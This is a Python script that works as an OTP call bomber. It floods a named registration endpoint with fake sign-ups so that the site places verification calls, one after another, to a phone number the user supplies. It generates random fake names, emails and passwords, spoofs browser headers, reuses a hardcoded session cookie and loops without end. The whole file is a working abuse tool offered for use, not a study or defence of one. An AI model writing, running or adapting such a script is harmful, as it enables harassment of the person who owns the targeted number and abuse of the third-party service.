import asyncio
import random
import string
import aiohttp


TARGET_URL = "https://call.ihp.bd/register.php"
DELAY_SECONDS = 1  # প্রয়োজনে 0.5 বা 2 দিতে পারেন

FIRST_NAMES = [
    "Tanvir", "Rashed", "Naim", "Sakib", "Sajid",
    "Arif", "Fahim", "Mahmud", "Mehedi", "Rafi",
    "Nusrat", "Tania", "Mim", "Farhana", "Sumaiya",
]
LAST_NAMES = [
    "Hasan", "Islam", "Ahmed", "Hossain", "Rahman",
    "Chowdhury", "Karim", "Mia", "Sarkar", "Uddin",
    "Akter", "Begum", "Khatun",
]
EMAIL_DOMAINS = ["gmail.com", "yahoo.com", "outlook.com"]

HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/159.0.0.0 Mobile Safari/537.36"
    ),
    "Accept": (
        "text/html,application/xhtml+xml,application/xml;q=0.9,"
        "image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,"
        "application/signed-exchange;v=b3;q=0.7"
    ),
    "Accept-Encoding": "gzip, deflate, br",
    "Content-Type": "application/x-www-form-urlencoded",
    "Cache-Control": "max-age=0",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?1",
    "sec-ch-ua-platform": '"Android"',
    "Upgrade-Insecure-Requests": "1",
    "Origin": "https://call.ihp.bd",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Referer": "https://call.ihp.bd/register.php",
    "Accept-Language": "en-US,en;q=0.9,bn;q=0.8",
    "Cookie": "PHPSESSID=c45e5eca73c753ebca436e519101d2b2",
}


def generate_bd_name() -> tuple[str, str, str]:
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    full_name = f"{first} {last}"
    tag = random.randint(1000, 9999)
    domain = random.choice(EMAIL_DOMAINS)
    email = f"{first.lower()}.{last.lower()}{tag}@{domain}"
    return full_name, email


def generate_password(length: int = 10) -> str:
    chars = string.ascii_letters + string.digits
    return "".join(random.choices(chars, k=length))


async def send_request(session: aiohttp.ClientSession, phone: str) -> None:
    name, email = generate_bd_name()
    form_data = {
        "action": "register_submit",
        "otp_method": "call",
        "name": name,
        "email": email,
        "phone": phone,
        "password": generate_password(),
        "ref_code": "",
    }
    try:
        async with session.post(
            TARGET_URL,
            headers=HEADERS,
            data=form_data,
            allow_redirects=True,
            timeout=10,
        ) as resp:
            print(resp.status)
    except aiohttp.ClientResponseError as err:
        print(err.status)
    except Exception:
        print("error")


async def main() -> None:
    phone = input("Enter number (example: 01xxxxxxxx): ").strip()
    if not phone:
        print("number required")
        return

    async with aiohttp.ClientSession() as session:
        while True:
            await send_request(session, phone)
            if DELAY_SECONDS > 0:
                await asyncio.sleep(DELAY_SECONDS)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nstopped")
